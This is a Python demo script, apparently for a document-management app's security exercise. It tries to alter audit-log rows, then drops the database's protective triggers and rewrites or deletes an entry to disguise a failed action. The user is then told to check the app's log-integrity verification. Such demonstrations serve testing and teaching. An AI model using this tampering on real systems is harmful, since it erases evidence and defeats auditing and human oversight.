"""Scenario 7 live demo: try to rewrite or delete audit records directly in the database.

    python attacks/attack_tamper_audit.py            # try UPDATE/DELETE, then bypass triggers and edit a row
    python attacks/attack_tamper_audit.py --delete   # also delete that row
Then open Admin -> Audit log -> "Verify log integrity" in the web app.
Only for use against your own local SDMS instance. This permanently damages the demo log;
reset with: delete data/ and instance/, then run seed.py.
"""
import os
import sqlite3
import sys

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
db = sqlite3.connect(os.path.join(ROOT, "data", "sdms.db"))
target = db.execute("SELECT seq, action, outcome, actor_name FROM audit_log WHERE outcome != 'success'"
                    " ORDER BY seq LIMIT 1").fetchone() or \
    db.execute("SELECT seq, action, outcome, actor_name FROM audit_log ORDER BY seq LIMIT 1 OFFSET 1").fetchone()
print("Target entry:", target)

for sql in ("UPDATE audit_log SET outcome='success' WHERE seq=?", "DELETE FROM audit_log WHERE seq=?"):
    try:
        db.execute(sql, (target[0],))
        print("UNEXPECTED: succeeded:", sql)
    except sqlite3.DatabaseError as exc:
        print(f"Blocked by trigger ({exc}): {sql}")

print("Attacker with file access drops the triggers...")
db.execute("DROP TRIGGER IF EXISTS audit_no_update")
db.execute("DROP TRIGGER IF EXISTS audit_no_delete")
if "--delete" in sys.argv:
    db.execute("DELETE FROM audit_log WHERE seq=?", (target[0],))
    print(f"Deleted entry #{target[0]}")
else:
    db.execute("UPDATE audit_log SET outcome='success', details='routine access' WHERE seq=?", (target[0],))
    print(f"Rewrote entry #{target[0]} to look like a normal successful action")
db.commit()
print("Now verify the log in the admin UI.")
